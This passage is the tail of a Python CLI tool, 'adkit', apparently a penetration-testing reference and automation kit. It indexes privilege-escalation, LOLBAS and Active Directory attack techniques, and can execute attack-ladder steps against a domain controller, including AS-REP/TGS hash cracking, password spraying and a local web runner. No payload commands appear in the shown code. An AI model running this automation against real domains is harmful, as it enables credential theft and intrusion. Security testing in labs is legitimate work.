                    return self._send(400, json.dumps({"error": str(exc)}))
            return self._send(404, json.dumps({"error": "not found"}))

        def do_POST(self):
            if self.path != "/api/run":
                return self._send(404, json.dumps({"error": "not found"}))
            length = int(self.headers.get("Content-Length") or 0)
            payload = json.loads(self.rfile.read(length) or b"{}")
            cmd = (payload.get("cmd") or "").strip()
            query = urllib.parse.urlencode({
                "have": payload.get("have") or "no_creds",
                "domain": payload.get("domain") or "",
                "dc": payload.get("dc") or "",
                "host": payload.get("host") or "",
                **{k: payload.get(k) or "" for k in WEB_VALUE_KEYS},
            })
            plan = self._plan(query)
            allowed = [c for step in plan["steps"] for c in step["commands"]]
            if cmd not in allowed:
                return self._send(400, json.dumps(
                    {"error": "command is not in the current plan"}))
            try:
                output = run_command(cmd, args.timeout)
            except subprocess.TimeoutExpired:
                return self._send(504, json.dumps({"error": "timed out"}))
            evidence = parse_evidence(output)
            return self._send(200, json.dumps({
                "output": tail_lines(output, 80),
                "evidence": evidence,
                "next": state_from_evidence(evidence, plan["state"]),
            }))

    server = ThreadingHTTPServer((args.bind, args.port), Handler)
    print(f"adkit web on http://{args.bind}:{args.port}  (Ctrl-C to stop)")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass


def cmd_widget(args):
    shell = args.shell or Path(os.environ.get("SHELL", "/bin/bash")).name
    template = WIDGET_ZSH if "zsh" in shell else WIDGET_BASH
    print(template.replace("{{PY}}", shlex.quote(sys.executable))
                  .replace("{{SCRIPT}}", shlex.quote(str(Path(__file__).resolve()))), end="")


def cmd_facets(args):
    conn = connect()
    kinds = [args.kind] if args.kind else ["items", "services", "attacks"]
    for kind in kinds:
        rows = conn.execute(
            "SELECT * FROM facets WHERE fkind = ? ORDER BY key", (kind,)
        ).fetchall()
        print(f"== {kind} ({len(rows)}) ==")
        for row in rows:
            print(f"  {row['key']:<22} {clip(row['description'], 100)}")
        print()


def cmd_stats(args):
    conn = connect()
    meta = dict(conn.execute("SELECT key, value FROM meta").fetchall())
    print(f"index: {DB}")
    print(f"built: {meta.get('built_at', 'unknown')}")
    print(f"commits: {meta.get('commits', '{}')}\n")
    for row in conn.execute(
        "SELECT source, COUNT(*) n FROM entries GROUP BY source ORDER BY source"
    ):
        techs = conn.execute(
            "SELECT COUNT(*) FROM techniques t JOIN entries e ON e.id = t.entry_id"
            " WHERE e.source = ?", (row["source"],)
        ).fetchone()[0]
        print(f"  {row['source']:<10} {row['n']:>4} entries  {techs:>5} techniques")
    print(f"\n  {'total':<10} {conn.execute('SELECT COUNT(*) FROM entries').fetchone()[0]:>4}"
          f" entries  {conn.execute('SELECT COUNT(*) FROM techniques').fetchone()[0]:>5} techniques")
    print("\ntop technique kinds:")
    for row in conn.execute(
        "SELECT kind, COUNT(*) n FROM techniques WHERE kind != ''"
        " GROUP BY kind ORDER BY n DESC LIMIT 10"
    ):
        print(f"  {row['n']:>5}  {row['kind']}")


def cmd_export(args):
    conn = connect()
    out = []
    for row in conn.execute("SELECT * FROM entries ORDER BY source, name"):
        out.append({
            "source": row["source"], "name": row["name"],
            "platform": row["platform"], "description": row["description"],
            "meta": json.loads(row["meta"] or "{}"),
            "techniques": [dict(t) for t in techs_for(conn, row["id"])],
        })
    text = json.dumps(out, indent=2)
    if args.out:
        Path(args.out).write_text(text)
        print(f"wrote {len(out)} entries to {args.out}")
    else:
        print(text)


# --------------------------------------------------------------------------- cli


def main(argv=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    if len(argv) == 2 and argv[0] in ("_preview", "_preview_tech"):
        try:
            (preview_entry if argv[0] == "_preview" else preview_tech)(int(argv[1]))
        except sqlite3.Error:
            pass
        return

    parser = argparse.ArgumentParser(
        prog="adkit",
        description="Offline privesc, LOLBAS, Active Directory and methodology reference.",
    )
    sub = parser.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("build", help="clone/refresh sources and (re)build the index")
    p.add_argument("--refresh", action="store_true", help="git pull existing checkouts first")
    p.set_defaults(func=cmd_build)

    def search_args(p):
        p.add_argument("query", nargs="*", default=None, help="search terms")
        p.add_argument("-s", "--source", choices=sorted(REPOS), help="limit to one project")
        p.add_argument("-p", "--platform", help="linux | windows")
        p.add_argument("-k", "--kind", help="technique kind, e.g. shell, Download")
        p.add_argument("-c", "--context", help="execution context, e.g. sudo, suid")
        p.add_argument("--have", help="WADComs 'you have': creds, hash, tgt, shell ...")
        p.add_argument("--service", help="WADComs service, e.g. SMB, LDAP")
        p.add_argument("--attack", help="WADComs attack type, e.g. PrivEsc, Enumeration")
        p.add_argument("-n", "--limit", type=int, default=15)
        p.add_argument("--tech-limit", type=int, default=2,
                       help="commands shown per entry in search results")
        p.add_argument("--json", action="store_true")

    p = sub.add_parser("search", help="full-text search across every source")
    search_args(p)
    p.set_defaults(func=cmd_search)

    p = sub.add_parser("pick", help="browse entries in fzf and copy a command")
    search_args(p)
    p.add_argument("--no-copy", action="store_true",
                   help="print the command instead of copying it")
    p.add_argument("--no-save", action="store_true",
                   help="do not log the yanked command to the runbook")
    p.add_argument("--runbook", help="runbook path (default: data/runbook.md)")
    p.set_defaults(func=cmd_pick, limit=500, json=False, tech_limit=2)

    p = sub.add_parser("show", help="full detail + every command for one name")
    p.add_argument("name")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_show)

    p = sub.add_parser("ad", help="WADComs techniques, filtered by what you already have")
    p.add_argument("query", nargs="*", default=None)
    p.add_argument("--have", help="creds, hash, tgt, tgs, shell, pfx, no_creds ...")
    p.add_argument("--service", help="SMB, LDAP, Kerberos, MSSQL, RDP ...")
    p.add_argument("--domain", help="fill the recipes with your lab domain (replaces test.local)")
    p.add_argument("--dc", help="DC IP(s), comma-separated, replacing 10.10.10.1")
    p.add_argument("--host", help="workstation IP(s) for shell steps, comma-separated "
                                   "(replaces 10.10.10.1/HOST in Shell transitions)")
    p.add_argument("--attack", help="PrivEsc, Enumeration, LateralMovement, ...")
    p.add_argument("--next", action="store_true",
                   help="show what this credential type unlocks next")
    p.add_argument("--save", action="store_true",
                   help="append this step to the runbook (with --next)")
    p.add_argument("--runbook", help="runbook path (default: data/runbook.md)")
    p.add_argument("-n", "--limit", type=int, default=25)
    p.set_defaults(func=cmd_ad, source=None, platform=None, kind=None, context=None,
                  json=False)

    p = sub.add_parser("doctor", help="check the tooling the AD ladder needs on this host")
    p.add_argument("--dc", help="also probe a domain controller (88/389/445); comma-separated "
                                "list accepted")
    p.set_defaults(func=cmd_doctor)

    p = sub.add_parser("validate", help="probe every ladder step against a DC and report what works")
    p.add_argument("--dc", required=True, help="DC IP(s), comma-separated")
    p.add_argument("--domain", help="lab domain, substituted into the probed commands")
    p.add_argument("--have", help="only this ladder state (default: all states)")
    p.add_argument("--timeout", type=float, default=2.0, help="TCP probe timeout per port")
    p.set_defaults(func=cmd_validate)

    p = sub.add_parser("session", help="walk the ladder, run each step and advance on its output")
    p.add_argument("--have", default="no_creds", help="starting ladder state")
    p.add_argument("--domain", required=True, help="lab domain")
    p.add_argument("--dc", required=True, help="DC IP(s); the first is used")
    p.add_argument("--host", help="workstation IP for shell transitions")
    p.add_argument("--user", help="account name to fill into commands")
    p.add_argument("--password", help="plaintext password")
    p.add_argument("--hash", help="NT hash")
    p.add_argument("--pfx", help="client certificate (pfx)")
    p.add_argument("--users-file", help="username list for roasting/spraying")
    p.add_argument("--ccache", help="Kerberos ccache file")
    p.add_argument("--service", help="prefer this transport (SMB, Kerberos, WinRM ...)")
    p.add_argument("--goal", choices=["tgt", "hash", "shell"], default="hash")
    p.add_argument("--crack", action="store_true",
                   help="crack AS-REP/TGS hashes with hashcat and keep going")
    p.add_argument("--wordlist", default="/usr/share/wordlists/rockyou.txt",
                   help="wordlist for --crack")
    p.add_argument("--timeout", type=float, default=300, help="per-command timeout")
    p.add_argument("--yes", action="store_true", help="run steps without asking")
    p.add_argument("--dry-run", action="store_true", help="show the plan, run nothing")
    p.add_argument("--no-save", action="store_true", help="do not log to the runbook")
    p.add_argument("--runbook", help="runbook path (default: data/runbook.md)")
    p.set_defaults(func=cmd_session)

    p = sub.add_parser("web", help="local browser UI: pick what you hold, run the next step")
    p.add_argument("--bind", default="127.0.0.1", help="interface to listen on")
    p.add_argument("--port", type=int, default=8765)
    p.add_argument("--timeout", type=float, default=300, help="per-command timeout")
    p.set_defaults(func=cmd_web)

    p = sub.add_parser("widget", help="print a Ctrl-G shell binding that yanks a command")
    p.add_argument("--shell", choices=["zsh", "bash"])
    p.set_defaults(func=cmd_widget)

    p = sub.add_parser("facets", help="list WADComs 'have', services and attack types")
    p.add_argument("kind", nargs="?", choices=["items", "services", "attacks"])
    p.set_defaults(func=cmd_facets)

    p = sub.add_parser("stats", help="index contents and freshness")
    p.set_defaults(func=cmd_stats)

    p = sub.add_parser("export", help="dump the whole index as JSON")
    p.add_argument("-o", "--out", help="write to file instead of stdout")
    p.set_defaults(func=cmd_export)

    args = parser.parse_args(argv)
    if isinstance(getattr(args, "query", None), list):
        args.query = " ".join(args.query) or None
    args.func(args)


if __name__ == "__main__":
    main()
